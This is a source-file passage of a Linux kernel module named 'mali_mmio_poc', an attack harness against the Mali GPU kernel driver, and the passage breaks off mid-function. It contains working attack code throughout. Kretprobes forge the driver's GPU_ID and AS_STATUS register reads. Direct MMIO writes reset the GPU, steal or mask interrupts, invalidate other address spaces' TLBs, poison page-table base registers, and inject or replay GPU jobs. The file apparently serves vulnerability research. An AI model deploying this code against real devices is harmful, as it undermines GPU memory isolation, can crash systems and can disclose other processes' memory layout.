// SPDX-License-Identifier: GPL-2.0
#include <linux/atomic.h>
#include <linux/bitops.h>
#include <linux/compiler.h>
#include <linux/completion.h>
#include <linux/init.h>
#include <linux/delay.h>
#include <linux/io.h>
#include <linux/ioport.h>
#include <linux/jiffies.h>
#include <linux/kthread.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/notifier.h>
#include <linux/of.h>
#include <linux/of_address.h>
#include <linux/printk.h>
#include <linux/ptrace.h>
#include <linux/sched.h>
#include <linux/string.h>
#include <linux/types.h>

#include "mali_kbase_regmap_jm_enums.h"

#define DRV_NAME "mali_mmio_poc"
#define MALI_MODULE_NAME "mali_kbase"

#define AS_STATUS_ACTIVE_MASK BIT(0)

#define P1_DEFAULT_GPU_ID 0x60a00010U

#define MALI_HIKEY960_MMIO_BASE 0xe82c0000ULL
#define MALI_HIKEY960_MMIO_SIZE 0x4000U

#define MALI_REG_GPU_ID         0x000U
#define MALI_REG_L2_FEATURES    0x004U
#define MALI_REG_AS_PRESENT     0x018U
#define MALI_REG_JS_PRESENT     0x01CU
#define MALI_REG_SHADER_PRESENT 0x100U
#define MALI_REG_TILER_PRESENT  0x110U
#define MALI_REG_L2_PRESENT     0x120U
#define MALI_REG_GPU_USER_OUT0  0x500U

#define MALI_REG_GPU_IRQ_RAWSTAT 0x020U
#define MALI_REG_GPU_IRQ_CLEAR   0x024U
#define MALI_REG_GPU_IRQ_MASK    0x028U
#define MALI_REG_GPU_IRQ_STATUS  0x02CU
#define MALI_REG_GPU_STATUS      0x034U
#define MALI_REG_GPU_COMMAND     0x030U
#define MALI_REG_GPU_FAULTSTATUS 0x03CU

#define MALI_REG_GPU_VER         0x000U
#define MALI_REG_GPU_L2_FEATURES 0x004U
#define MALI_REG_GPU_CORE_FEATURES 0x008U
#define MALI_REG_GPU_TILER_FEATURES 0x00CU
#define MALI_REG_GPU_MEM_FEATURES 0x010U
#define MALI_REG_GPU_MMU_FEATURES 0x014U
#define MALI_REG_GPU_THREAD_MAX_THREADS        0x0A0U
#define MALI_REG_GPU_THREAD_MAX_WORKGROUP_SIZE 0x0A4U
#define MALI_REG_GPU_THREAD_MAX_BARRIER_SIZE   0x0A8U
#define MALI_REG_GPU_THREAD_FEATURES           0x0ACU
#define MALI_REG_GPU_COHERENCY_FEATURES        0x300U

#define MALI_REG_L2_MMU_CONFIG   0xF0CU

#define MALI_REG_GPU_RAW_STATUS  0x034U
#define MALI_REG_GPU_FAULTSTATUS_LO 0x03CU
#define MALI_REG_GPU_FAULTSTATUS_HI 0x040U
#define MALI_REG_GPU_FAULTADDRESS_LO 0x044U
#define MALI_REG_GPU_FAULTADDRESS_HI 0x048U

#define JS_FEATURES_BASE         0x0C0U
#define JS_FEATURES_STRIDE       0x004U

#define MALI_REG_SHADER_READY_LO 0x140U
#define MALI_REG_SHADER_READY_HI 0x144U
#define MALI_REG_TILER_READY_LO  0x150U
#define MALI_REG_TILER_READY_HI  0x154U
#define MALI_REG_L2_READY_LO     0x160U
#define MALI_REG_L2_READY_HI     0x164U
#define MALI_REG_SHADER_PWRTRANS_LO  0x200U
#define MALI_REG_TILER_PWRTRANS_LO   0x210U
#define MALI_REG_L2_PWRTRANS_LO      0x220U
#define MALI_REG_SHADER_PWRACTIVE_LO 0x240U
#define MALI_REG_TILER_PWRACTIVE_LO  0x250U
#define MALI_REG_L2_PWRACTIVE_LO     0x260U

#define GPU_CMD_NOP              0x00U
#define GPU_CMD_SOFT_RESET       0x01U
#define GPU_CMD_HARD_RESET       0x02U
#define GPU_CMD_PRFCNT_CLEAR     0x03U
#define GPU_CMD_CLEAN_INV_CACHES 0x08U

#define JOB_CONTROL_BASE         0x1000U
#define JOB_IRQ_RAWSTAT          0x000U
#define JOB_IRQ_CLEAR            0x004U
#define JOB_IRQ_MASK             0x008U
#define JOB_IRQ_STATUS           0x00CU
#define JOB_IRQ_JS_STATE         0x010U
#define EVENT_IRQ_RAWSTAT        0x020U
#define EVENT_IRQ_CLEAR          0x024U
#define EVENT_IRQ_MASK           0x028U
#define EVENT_IRQ_STATUS         0x02CU

#define JOB_SLOT0_BASE           0x800U
#define JOB_SLOT_STRIDE          0x80U
#define JS_HEAD_LO               0x00U
#define JS_HEAD_HI               0x04U
#define JS_TAIL_LO               0x08U
#define JS_TAIL_HI               0x0CU
#define JS_AFFINITY_LO           0x10U
#define JS_AFFINITY_HI           0x14U
#define JS_CONFIG                0x18U
#define JS_XAFFINITY             0x1CU
#define JS_COMMAND               0x20U
#define JS_STATUS                0x24U
#define JS_HEAD_NEXT_LO          0x40U
#define JS_HEAD_NEXT_HI          0x44U
#define JS_AFFINITY_NEXT_LO      0x50U
#define JS_AFFINITY_NEXT_HI      0x54U
#define JS_CONFIG_NEXT           0x58U
#define JS_XAFFINITY_NEXT        0x5CU
#define JS_COMMAND_NEXT          0x60U

#define JS_FEATURE_COMPUTE_JOB          BIT(4)
#define JS_CONFIG_JOB_CHAIN_FLAG        BIT(11)
#define JS_CONFIG_ENABLE_FLUSH_REDUCTION BIT(14)
#define JS_CONFIG_DISABLE_DESCRIPTOR_WR_BK BIT(15)

#define JOB_IRQ_SLOT_DONE(js)    BIT(js)
#define JOB_IRQ_SLOT_FAILED(js)  BIT((js) + 16U)
#define JOB_IRQ_SLOT_MASK(js)    (JOB_IRQ_SLOT_DONE(js) | \
				 JOB_IRQ_SLOT_FAILED(js))

#define JS_CMD_NOP               0x00U
#define JS_CMD_START             0x01U
#define JS_CMD_SOFT_STOP         0x02U
#define JS_CMD_HARD_STOP         0x03U
#define JS_CMD_SOFT_STOP_0       0x04U
#define JS_CMD_HARD_STOP_0       0x05U
#define JS_CMD_SOFT_STOP_1       0x06U
#define JS_CMD_HARD_STOP_1       0x07U

#define JS_STATUS_ACTIVE         0x08U

#define MMU_CONTROL_BASE         0x2000U
#define MMU_IRQ_RAWSTAT          0x000U
#define MMU_IRQ_CLEAR            0x004U
#define MMU_IRQ_MASK             0x008U
#define MMU_IRQ_STATUS           0x00CU

#define MMU_AS0_BASE             0x400U
#define MMU_AS_STRIDE            0x40U
#define AS_TRANSTAB_LO           0x00U
#define AS_TRANSTAB_HI           0x04U
#define AS_MEMATTR_LO            0x08U
#define AS_MEMATTR_HI            0x0CU
#define AS_LOCKADDR_LO           0x10U
#define AS_LOCKADDR_HI           0x14U
#define AS_COMMAND               0x18U
#define AS_FAULTSTATUS           0x1CU
#define AS_FAULTADDRESS_LO       0x20U
#define AS_FAULTADDRESS_HI       0x24U
#define AS_STATUS                0x28U
#define AS_TRANSCFG_LO           0x30U
#define AS_TRANSCFG_HI           0x34U

#define AS_CMD_NOP               0x00U
#define AS_CMD_UPDATE            0x01U
#define AS_CMD_LOCK              0x02U
#define AS_CMD_UNLOCK            0x03U
#define AS_CMD_FLUSH_PT          0x04U
#define AS_CMD_FLUSH_MEM         0x05U

#define AS_LOCKADDR_LARGE_1TIB   0x0000000000000027ULL
#define AS_LOCKADDR_MAX_256TIB   0x000000000000002FULL

#define JOB_SLOT_REG_ABS(slot, reg) \
	(JOB_CONTROL_BASE + JOB_SLOT0_BASE + (slot) * JOB_SLOT_STRIDE + (reg))

#define MMU_AS_REG_ABS(as, reg) \
	(MMU_CONTROL_BASE + MMU_AS0_BASE + (as) * MMU_AS_STRIDE + (reg))

#define mmio_check(name, fmt, ...) \
	pr_info(DRV_NAME ": check:%s " fmt "\n", name, ##__VA_ARGS__)
#define mmio_check_fail(name, ret, fmt, ...) \
	pr_err(DRV_NAME ": check:%s failed ret=%d " fmt "\n", name, ret, ##__VA_ARGS__)

static unsigned long long phys_base;
module_param(phys_base, ullong, 0444);
MODULE_PARM_DESC(phys_base, "Mali MMIO physical base. If zero, try device tree first.");

static unsigned int map_size = MALI_HIKEY960_MMIO_SIZE;
module_param_named(resource_size, map_size, uint, 0444);
MODULE_PARM_DESC(resource_size, "Mali MMIO mapping size in bytes.");

static bool use_device_tree = true;
module_param(use_device_tree, bool, 0444);
MODULE_PARM_DESC(use_device_tree, "Resolve Mali MMIO resource from device tree when phys_base is zero.");

static bool claim_region;
module_param(claim_region, bool, 0444);
MODULE_PARM_DESC(claim_region, "Request the MMIO memory region before ioremap.");

static bool read_presence_regs;
module_param(read_presence_regs, bool, 0644);
MODULE_PARM_DESC(read_presence_regs, "Read 64-bit presence registers using paired 32-bit accesses during insmod.");

static bool run_write_test;
module_param(run_write_test, bool, 0644);
MODULE_PARM_DESC(run_write_test, "Run the write/readback/restore primitive test during insmod.");

static unsigned int write_offset = MALI_REG_GPU_USER_OUT0;
module_param(write_offset, uint, 0644);
MODULE_PARM_DESC(write_offset, "32-bit MMIO register offset used by the write test.");

static unsigned int write_value = 0x5a5ac3c3U;
module_param(write_value, uint, 0644);
MODULE_PARM_DESC(write_value, "32-bit value written by the write test.");

#define ATTACK_NONE              0
#define ATTACK_GPU_ID_IAGO       1
#define ATTACK_GPU_FINGERPRINT   2
#define ATTACK_L2_CONFIG_TAMPER  3
#define ATTACK_SHADER_READY_READ 4
#define ATTACK_GPU_HARD_RESET    5
#define ATTACK_GPU_SOFT_RESET    6
#define ATTACK_CLEAR_IRQ         7
#define ATTACK_IRQ_ACK_THEFT     8
#define ATTACK_MASK_IRQ          9
#define ATTACK_CLEAR_MASK_IRQ    10
#define ATTACK_IRQ_ACK_MASK      11
#define ATTACK_CROSS_AS_TLB_INV  12
#define ATTACK_HARD_STOP_SLOT    13
#define ATTACK_JOB_INJECT        14
#define ATTACK_JOB_RESUBMIT      15
#define ATTACK_TLB_OVERLOAD      16
#define ATTACK_AS_LOCKADDR_POISON 17
#define ATTACK_TRANSTAB_ZERO     18
#define ATTACK_TRANSTAB_POISON   19
#define ATTACK_TRANSTAB_TOCTOU   20
#define ATTACK_AFFINITY_HIJACK   21
#define ATTACK_CONCURRENT_TJOB   22
#define ATTACK_VA_DISCLOSURE     23
#define ATTACK_AS_STATUS_IAGO    24

static unsigned int attack_mode;
module_param(attack_mode, uint, 0644);
MODULE_PARM_DESC(attack_mode, "Attack mode: 0=none 1=cap_spoof 2=gpu_fingerprint 3=l2_config_tamper 4=shader_ready_read 5=hard_reset 6=soft_reset 7=clear_irq 8=irq_ack_theft 9=mask_irq 10=clear_mask_irq 11=irq_ack_mask 12=cross_as_tlb_inv 13=hard_stop 14=job_inject 15=job_resubmit 16=tlb_overload 17=as_lockaddr_poison 18=transtab_zero 19=transtab_poison 20=transtab_toctou 21=affinity_hijack 22=concurrent_tjob 23=va_disclosure 24=as_status_busy");

static unsigned int target_as;
module_param(target_as, uint, 0644);
MODULE_PARM_DESC(target_as, "Target address space (0-15) for direct-MMIO AS/MMU attacks (modes 12,17,18,19,22; mode 23 fallback).");

static unsigned int target_js;
module_param(target_js, uint, 0644);
MODULE_PARM_DESC(target_js, "Target job slot (0-15) for job-slot attacks and victim-AS resolution (modes 13-16,20-22).");

static unsigned int destructive_as_count = 1;
module_param(destructive_as_count, uint, 0644);
MODULE_PARM_DESC(destructive_as_count, "Live-AS target count for mode 12; consecutive AS fan-out width for modes 17-19 and 22.");

static unsigned int irq_steal_loops = 1;
module_param(irq_steal_loops, uint, 0644);
MODULE_PARM_DESC(irq_steal_loops, "Number of IRQ rawstat poll/clear attempts for modes 7, 8, 10, and 11.");

static unsigned int irq_steal_delay_us;
module_param(irq_steal_delay_us, uint, 0644);
MODULE_PARM_DESC(irq_steal_delay_us, "Delay between IRQ poll attempts for modes 7, 8, 10, and 11, in microseconds.");

static unsigned int mmu_stress_loops = 1;
module_param(mmu_stress_loops, uint, 0644);
MODULE_PARM_DESC(mmu_stress_loops,
		 "Number of supported LOCK+FLUSH_MEM sequences for modes 12 and 16.");

static unsigned int mmu_poll_timeout_us = 5000;
module_param(mmu_poll_timeout_us, uint, 0644);
MODULE_PARM_DESC(mmu_poll_timeout_us,
		 "Bounded AS_STATUS idle wait for MMU command sequences.");

static unsigned int cross_as_discovery_ms = 1000;
module_param(cross_as_discovery_ms, uint, 0644);
MODULE_PARM_DESC(cross_as_discovery_ms,
		 "Mode 12: bounded window for discovering the requested live AS set.");

static unsigned int cross_as_discovery_delay_us = 50;
module_param(cross_as_discovery_delay_us, uint, 0644);
MODULE_PARM_DESC(cross_as_discovery_delay_us,
		 "Mode 12: delay between live-AS discovery scans.");

static unsigned int job_resubmit_poll_timeout_us = 100000;
module_param(job_resubmit_poll_timeout_us, uint, 0644);
MODULE_PARM_DESC(job_resubmit_poll_timeout_us,
			 "Mode 15: bounded wait for a live source job and an idle replay slot.");

static unsigned int job_resubmit_replay_js = 2;
module_param(job_resubmit_replay_js, uint, 0644);
MODULE_PARM_DESC(job_resubmit_replay_js,
			 "Mode 15: idle compute-capable destination slot for concurrent replay.");

static unsigned int l2_aid_limit = 1;
module_param(l2_aid_limit, uint, 0644);
MODULE_PARM_DESC(l2_aid_limit,
		 "Mode 3: AID outstanding-request limit encoding (0..3, 1 is strongest).");

static unsigned int pm_sample_count = 1;
module_param(pm_sample_count, uint, 0644);
MODULE_PARM_DESC(pm_sample_count, "Mode 4: number of PM-state samples.");

static unsigned int pm_sample_delay_us;
module_param(pm_sample_delay_us, uint, 0644);
MODULE_PARM_DESC(pm_sample_delay_us, "Mode 4: delay between PM-state samples.");

static unsigned int p23_poll_ms = 10000;
module_param(p23_poll_ms, uint, 0644);
MODULE_PARM_DESC(p23_poll_ms, "Mode 23: fault-register capture window in milliseconds.");

static unsigned int p23_poll_delay_us = 50;
module_param(p23_poll_delay_us, uint, 0644);
MODULE_PARM_DESC(p23_poll_delay_us, "Mode 23: delay between fault-register scans.");

static unsigned int p23_scan_as_count = 16;
module_param(p23_scan_as_count, uint, 0644);
MODULE_PARM_DESC(p23_scan_as_count, "Mode 23: maximum number of address spaces to scan.");

static unsigned int p1_gpu_id = P1_DEFAULT_GPU_ID;
module_param(p1_gpu_id, uint, 0644);
MODULE_PARM_DESC(p1_gpu_id,
		 "P1: forged 32-bit GPU_ID value (default 0x60a00010: Mali-G71 r0p1).");

static unsigned long p1_skip;
module_param(p1_skip, ulong, 0644);
MODULE_PARM_DESC(p1_skip, "P1: matching GPU_ID returns to leave authentic first.");

static unsigned long p1_count;
module_param(p1_count, ulong, 0644);
MODULE_PARM_DESC(p1_count,
		 "P1: number of differing GPU_ID returns to forge after p1_skip (0=unlimited).");

static unsigned long p24_skip;
module_param(p24_skip, ulong, 0644);
MODULE_PARM_DESC(p24_skip, "P24: matching AS_STATUS returns to leave authentic first.");

static unsigned int p24_as;
module_param(p24_as, uint, 0644);
MODULE_PARM_DESC(p24_as, "P24: target address space (0-15).");

static unsigned long p24_count;
module_param(p24_count, ulong, 0644);
MODULE_PARM_DESC(p24_count,
		 "P24: number of idle AS_STATUS returns to forge after p24_skip (0=unlimited).");

static unsigned int maxactive = 128;
module_param(maxactive, uint, 0444);
MODULE_PARM_DESC(maxactive, "Maximum concurrent Iago kretprobe instances.");

static unsigned int log_every = 100000;
module_param(log_every, uint, 0644);
MODULE_PARM_DESC(log_every,
		 "Log every Nth forged return after the first four (0=only first four).");

enum iago_action {
	IAGO_NONE,
	IAGO_P1_GPU_ID,
	IAGO_P24_AS_STATUS,
};

struct iago_read32_data {
	enum iago_action action;
	u32 reg_enum;
	unsigned long kbdev;
};

static atomic64_t p1_matches = ATOMIC64_INIT(0);
static atomic64_t p1_forged = ATOMIC64_INIT(0);
static atomic64_t p1_getter_forged = ATOMIC64_INIT(0);
static atomic64_t p1_read32_forged = ATOMIC64_INIT(0);
static atomic64_t p24_matches = ATOMIC64_INIT(0);
static atomic64_t p24_forged = ATOMIC64_INIT(0);

static struct kretprobe iago_read32_probe;
static struct kretprobe iago_gpu_id_probe;
static bool iago_probes_registered;
static bool iago_notifier_registered;
static unsigned int active_iago_mode;
static DEFINE_MUTEX(iago_probes_lock);

static u32 p24_status_enum(unsigned int as_nr)
{
	const u32 as0 = MMU_STAGE1__ST1MMU__AS0__STATUS;
	const u32 stride = MMU_STAGE1__ST1MMU__AS1__STATUS -
			   MMU_STAGE1__ST1MMU__AS0__STATUS;

	return as0 + as_nr * stride;
}

static bool p24_reg_matches(u32 reg_enum)
{
	const unsigned int as_nr = READ_ONCE(p24_as);

	return as_nr <= 15 && reg_enum == p24_status_enum(as_nr);
}

static bool iago_skip_allows(atomic64_t *matches, unsigned long skip,
			     s64 *match)
{
	*match = atomic64_inc_return(matches);
	return (u64)*match > (u64)skip;
}

static bool iago_forge_budget_take(atomic64_t *forged, unsigned long count,
				   s64 *forged_hit)
{
	*forged_hit = atomic64_inc_return(forged);
	if (count && (u64)*forged_hit > (u64)count) {
		atomic64_dec(forged);
		return false;
	}

	return true;
}

static bool iago_should_log(s64 forged)
{
	const unsigned int every = READ_ONCE(log_every);

	if (forged <= 4)
		return true;

	return every && ((u64)forged % every) == 0;
}

static int iago_read32_entry(struct kretprobe_instance *ri,
			     struct pt_regs *regs)
{
	struct iago_read32_data *data = (struct iago_read32_data *)ri->data;
	const u32 reg_enum = (u32)regs_get_kernel_argument(regs, 1);

	data->action = IAGO_NONE;
	data->reg_enum = reg_enum;
	data->kbdev = regs_get_kernel_argument(regs, 0);

	if (active_iago_mode == ATTACK_GPU_ID_IAGO &&
	    reg_enum == GPU_CONTROL__GPU_ID)
		data->action = IAGO_P1_GPU_ID;
	else if (active_iago_mode == ATTACK_AS_STATUS_IAGO &&
		 p24_reg_matches(reg_enum))
		data->action = IAGO_P24_AS_STATUS;

	return data->action == IAGO_NONE;
}

NOKPROBE_SYMBOL(iago_read32_entry);

static int iago_read32_return(struct kretprobe_instance *ri,
			      struct pt_regs *regs)
{
	struct iago_read32_data *data = (struct iago_read32_data *)ri->data;
	const u32 authentic = (u32)regs_return_value(regs);
	u32 forged;
	s64 match;
	s64 forged_hit;

	switch (data->action) {
	case IAGO_P1_GPU_ID:
		if (!iago_skip_allows(&p1_matches, READ_ONCE(p1_skip), &match))
			return 0;

		forged = READ_ONCE(p1_gpu_id);
		if (forged == authentic) {
			if (match <= 4) {
				pr_info(DRV_NAME
					": P1_MATCH source=kbase_reg_read32 unchanged=authentic match=%lld pid=%d comm=%s kbdev=%p reg_enum=%u value=0x%08x\n",
					match, current->pid, current->comm,
					(void *)data->kbdev, data->reg_enum,
					authentic);
			}
			break;
		}

		if (!iago_forge_budget_take(&p1_forged, READ_ONCE(p1_count),
					    &forged_hit))
			break;
		regs_set_return_value(regs, (unsigned long)forged);
		atomic64_inc(&p1_read32_forged);
		if (iago_should_log(forged_hit)) {
			pr_info(DRV_NAME
				": P1_FORGE source=kbase_reg_read32 match=%lld forged=%lld pid=%d comm=%s kbdev=%p reg_enum=%u authentic=0x%08x returned=0x%08x\n",
				match, forged_hit, current->pid, current->comm,
				(void *)data->kbdev, data->reg_enum, authentic,
				forged);
		}
		break;

	case IAGO_P24_AS_STATUS:
		if (!iago_skip_allows(&p24_matches, READ_ONCE(p24_skip),
				      &match))
			return 0;

		forged = authentic | AS_STATUS_ACTIVE_MASK;
		if (forged == authentic) {
			if (match <= 4) {
				pr_info(DRV_NAME
					": P24_MATCH unchanged=already_active match=%lld pid=%d comm=%s kbdev=%p reg_enum=%u p24_as=%u authentic=0x%08x\n",
					match, current->pid, current->comm,
					(void *)data->kbdev, data->reg_enum,
					READ_ONCE(p24_as), authentic);
			}
			break;
		}

		if (!iago_forge_budget_take(&p24_forged, READ_ONCE(p24_count),
					    &forged_hit))
			break;
		regs_set_return_value(regs, (unsigned long)forged);
		if (iago_should_log(forged_hit)) {
			pr_info(DRV_NAME
				": P24_FORGE match=%lld forged=%lld pid=%d comm=%s kbdev=%p reg_enum=%u p24_as=%u authentic=0x%08x returned=0x%08x\n",
				match, forged_hit, current->pid, current->comm,
				(void *)data->kbdev, data->reg_enum,
				READ_ONCE(p24_as), authentic, forged);
		}
		break;

	default:
		break;
	}

	return 0;
}

NOKPROBE_SYMBOL(iago_read32_return);

static int iago_gpu_id_entry(struct kretprobe_instance *ri,
			     struct pt_regs *regs)
{
	(void)ri;
	(void)regs;

	return active_iago_mode != ATTACK_GPU_ID_IAGO;
}

NOKPROBE_SYMBOL(iago_gpu_id_entry);

static int iago_gpu_id_return(struct kretprobe_instance *ri,
			      struct pt_regs *regs)
{
	const u64 authentic = (u64)regs_return_value(regs);
	u32 forged;
	s64 match;
	s64 forged_hit;

	(void)ri;

	if (!iago_skip_allows(&p1_matches, READ_ONCE(p1_skip), &match))
		return 0;

	forged = READ_ONCE(p1_gpu_id);
	if ((u64)forged == authentic) {
		if (match <= 4) {
			pr_info(DRV_NAME
				": P1_MATCH source=kbase_reg_get_gpu_id unchanged=authentic match=%lld pid=%d comm=%s value=0x%08x\n",
				match, current->pid, current->comm, forged);
		}
		return 0;
	}

	if (!iago_forge_budget_take(&p1_forged, READ_ONCE(p1_count),
				    &forged_hit))
		return 0;
	regs_set_return_value(regs, (unsigned long)forged);
	atomic64_inc(&p1_getter_forged);
	if (iago_should_log(forged_hit)) {
		pr_info(DRV_NAME
			": P1_FORGE source=kbase_reg_get_gpu_id match=%lld forged=%lld pid=%d comm=%s authentic=0x%016llx returned=0x%08x\n",
			match, forged_hit, current->pid, current->comm,
			(unsigned long long)authentic, forged);
	}

	return 0;
}

NOKPROBE_SYMBOL(iago_gpu_id_return);

static void mali_iago_reinit_probes(void)
{
	memset(&iago_read32_probe, 0, sizeof(iago_read32_probe));
	iago_read32_probe.handler = iago_read32_return;
	iago_read32_probe.entry_handler = iago_read32_entry;
	iago_read32_probe.data_size = sizeof(struct iago_read32_data);
	iago_read32_probe.maxactive = maxactive;
	iago_read32_probe.kp.symbol_name = "kbase_reg_read32";

	memset(&iago_gpu_id_probe, 0, sizeof(iago_gpu_id_probe));
	iago_gpu_id_probe.handler = iago_gpu_id_return;
	iago_gpu_id_probe.entry_handler = iago_gpu_id_entry;
	iago_gpu_id_probe.maxactive = maxactive;
	iago_gpu_id_probe.kp.symbol_name = "kbase_reg_get_gpu_id";
}

static int mali_iago_register_probes(bool verbose)
{
	int ret;

	mutex_lock(&iago_probes_lock);
	if (iago_probes_registered) {
		mutex_unlock(&iago_probes_lock);
		return 0;
	}

	mali_iago_reinit_probes();

	ret = register_kretprobe(&iago_read32_probe);
	if (ret) {
		if (verbose || ret != -ENOENT)
			mmio_check_fail("iago_probe_register", ret,
					"symbol=kbase_reg_read32");
		goto out;
	}

	if (active_iago_mode == ATTACK_GPU_ID_IAGO) {
		ret = register_kretprobe(&iago_gpu_id_probe);
		if (ret) {
			if (verbose || ret != -ENOENT)
				mmio_check_fail("iago_probe_register", ret,
						"symbol=kbase_reg_get_gpu_id");
			unregister_kretprobe(&iago_read32_probe);
			goto out;
		}
	}

	iago_probes_registered = true;
	mmio_check("iago_probes_registered",
		   "mode=%u read32=%p gpu_id=%p", active_iago_mode,
		   iago_read32_probe.kp.addr,
		   active_iago_mode == ATTACK_GPU_ID_IAGO ?
		   iago_gpu_id_probe.kp.addr : NULL);
out:
	mutex_unlock(&iago_probes_lock);
	return ret;
}

static void mali_iago_unregister_probes(void)
{
	mutex_lock(&iago_probes_lock);
	if (!iago_probes_registered) {
		mutex_unlock(&iago_probes_lock);
		return;
	}

	if (active_iago_mode == ATTACK_GPU_ID_IAGO)
		unregister_kretprobe(&iago_gpu_id_probe);
	unregister_kretprobe(&iago_read32_probe);
	iago_probes_registered = false;

	mmio_check("iago_probes_unregistered",
		   "mode=%u missed_read32=%d missed_gpu_id=%d",
		   active_iago_mode, iago_read32_probe.nmissed,
		   active_iago_mode == ATTACK_GPU_ID_IAGO ?
		   iago_gpu_id_probe.nmissed : 0);
	mutex_unlock(&iago_probes_lock);
}

static int mali_iago_module_notify(struct notifier_block *nb,
				   unsigned long action, void *data)
{
	struct module *mod = data;
	int ret;

	(void)nb;

	if (strcmp(mod->name, MALI_MODULE_NAME))
		return NOTIFY_DONE;

	switch (action) {
	case MODULE_STATE_COMING:
		mmio_check("iago_mali_coming",
			   "registering probes before driver init");
		ret = mali_iago_register_probes(true);
		if (ret)
			mmio_check_fail("iago_mali_coming", ret,
					"probe registration failed");
		break;
	case MODULE_STATE_GOING:
		mmio_check("iago_mali_going", "unregistering probes");
		mali_iago_unregister_probes();
		break;
	default:
		break;
	}

	return NOTIFY_DONE;
}

static struct notifier_block mali_iago_module_notifier = {
	.notifier_call = mali_iago_module_notify,
	.priority = 1,
};

static int mali_iago_start(unsigned int mode)
{
	int ret;

#if !defined(CONFIG_ARM64)
	mmio_check_fail("iago_init", -EOPNOTSUPP,
			"arm64 return-register semantics required");
	return -EOPNOTSUPP;
#endif

	if (!maxactive)
		return -EINVAL;
	if (mode == ATTACK_AS_STATUS_IAGO && p24_as > 15) {
		mmio_check_fail("iago_init", -EINVAL,
				"p24_as=%u out of range", p24_as);
		return -EINVAL;
	}

	active_iago_mode = mode;
	mmio_check("iago_init_begin",
		   "mode=%u p1_gpu_id=0x%08x p1_skip=%lu p1_count=%lu p24_as=%u p24_skip=%lu p24_count=%lu maxactive=%u",
		   mode, p1_gpu_id, p1_skip, p1_count, p24_as, p24_skip,
		   p24_count, maxactive);
	mmio_check("iago_enum_map",
		   "gpu_id=%u as0_status=%u as1_status=%u active_mask=0x%lx",
		   GPU_CONTROL__GPU_ID, p24_status_enum(0),
		   p24_status_enum(1), AS_STATUS_ACTIVE_MASK);

	ret = register_module_notifier(&mali_iago_module_notifier);
	if (ret) {
		mmio_check_fail("iago_notifier_register", ret, "");
		active_iago_mode = ATTACK_NONE;
		return ret;
	}
	iago_notifier_registered = true;

	ret = mali_iago_register_probes(false);
	if (!ret) {
		mmio_check("iago_init", "mali_state=already_loaded hooks=active");
		return 0;
	}
	if (ret == -ENOENT) {
		mmio_check("iago_init",
			   "mali_state=waiting_for_module hooks=pending");
		return 0;
	}

	unregister_module_notifier(&mali_iago_module_notifier);
	iago_notifier_registered = false;
	mali_iago_unregister_probes();
	active_iago_mode = ATTACK_NONE;
	mmio_check_fail("iago_init", ret, "probe registration failed");
	return ret;
}

static void mali_iago_stop(void)
{
	if (iago_notifier_registered) {
		unregister_module_notifier(&mali_iago_module_notifier);
		iago_notifier_registered = false;
	}
	mali_iago_unregister_probes();

	pr_info(DRV_NAME
		": check:iago_summary mode=%u p1_matches=%lld p1_forged=%lld p1_getter=%lld p1_read32=%lld p24_matches=%lld p24_forged=%lld\n",
		active_iago_mode, atomic64_read(&p1_matches),
		atomic64_read(&p1_forged),
		atomic64_read(&p1_getter_forged),
		atomic64_read(&p1_read32_forged),
		atomic64_read(&p24_matches), atomic64_read(&p24_forged));
	active_iago_mode = ATTACK_NONE;
}

struct mali_mmio_window {
	phys_addr_t phys;
	resource_size_t size;
	void __iomem *base;
	struct resource *claimed;
};

static struct mali_mmio_window mmio;
static struct task_struct *p23_poll_task;
static DECLARE_COMPLETION(p23_poll_done);
static bool l2_restore_pending;
static u32 l2_restore_value;
static bool irq_mask_restore_pending;
static u32 irq_mask_restore_gpu;
static u32 irq_mask_restore_job;
static u32 irq_mask_restore_event;
static bool p15_irq_mask_restore_pending;
static bool p15_replay_started;
static unsigned int p15_source_js_active;
static unsigned int p15_replay_js_active;
static u32 p15_irq_mask_restore_job;
static u32 p15_irq_mask_bits;

static bool mali_mmio_range_valid(const struct mali_mmio_window *win,
				  u32 offset, u32 width)
{
	if (!win->base)
		return false;
	if (width == 0 || offset > win->size)
		return false;
	if (width > win->size - offset)
		return false;
	if (offset & (width - 1))
		return false;

	return true;
}

static int mali_mmio_read32_checked(const struct mali_mmio_window *win,
				    u32 offset, u32 *value)
{
	if (!mali_mmio_range_valid(win, offset, sizeof(*value)))
		return -EINVAL;

	*value = readl(win->base + offset);
	return 0;
}

static int mali_mmio_write32_checked(const struct mali_mmio_window *win,
				     u32 offset, u32 value)
{
	if (!mali_mmio_range_valid(win, offset, sizeof(value)))
		return -EINVAL;

	writel(value, win->base + offset);
	return 0;
}

static int mali_mmio_read64_checked(const struct mali_mmio_window *win,
				    u32 offset, u64 *value)
{
	u32 low;
	u32 high;

	if (!mali_mmio_range_valid(win, offset, sizeof(*value)))
		return -EINVAL;

	low = readl(win->base + offset);
	high = readl(win->base + offset + sizeof(low));
	*value = ((u64)high << 32) | low;
	return 0;
}

static int mali_mmio_read64_stable(const struct mali_mmio_window *win,
				   u32 offset, u64 *value)
{
	u32 high_before;
	u32 high_after;
	u32 low;
	unsigned int attempt;

	if (!mali_mmio_range_valid(win, offset, sizeof(*value)))
		return -EINVAL;

	for (attempt = 0; attempt < 4; attempt++) {
		high_before = readl(win->base + offset + sizeof(u32));
		low = readl(win->base + offset);
		high_after = readl(win->base + offset + sizeof(u32));
		if (high_before == high_after) {
			*value = ((u64)high_after << 32) | low;
			return 0;
		}
	}

	return -EAGAIN;
}

static int mali_mmio_write64_checked(const struct mali_mmio_window *win,
				     u32 offset, u64 value)
{
	if (!mali_mmio_range_valid(win, offset, sizeof(value)))
		return -EINVAL;

	writel((u32)value, win->base + offset);
	writel((u32)(value >> 32), win->base + offset + sizeof(u32));
	return 0;
}

static int mali_mmio_wait_as_idle(const struct mali_mmio_window *win,
				  unsigned int as, u32 *last_status)
{
	unsigned int waited = 0;
	u32 status = 0;
	int ret;

	do {
		ret = mali_mmio_read32_checked(win,
				MMU_AS_REG_ABS(as, AS_STATUS), &status);
		if (ret)
			return ret;
		if (!(status & AS_STATUS_ACTIVE_MASK)) {
			if (last_status)
				*last_status = status;
			return 0;
		}
		udelay(1);
		waited++;
	} while (waited < max_t(unsigned int, mmu_poll_timeout_us, 1));

	if (last_status)
		*last_status = status;
	return -ETIMEDOUT;
}

static int mali_mmio_lock_flush(const struct mali_mmio_window *win,
				unsigned int as, u64 lockaddr,
				unsigned int *timeouts)
{
	u32 status = 0;
	int ret;

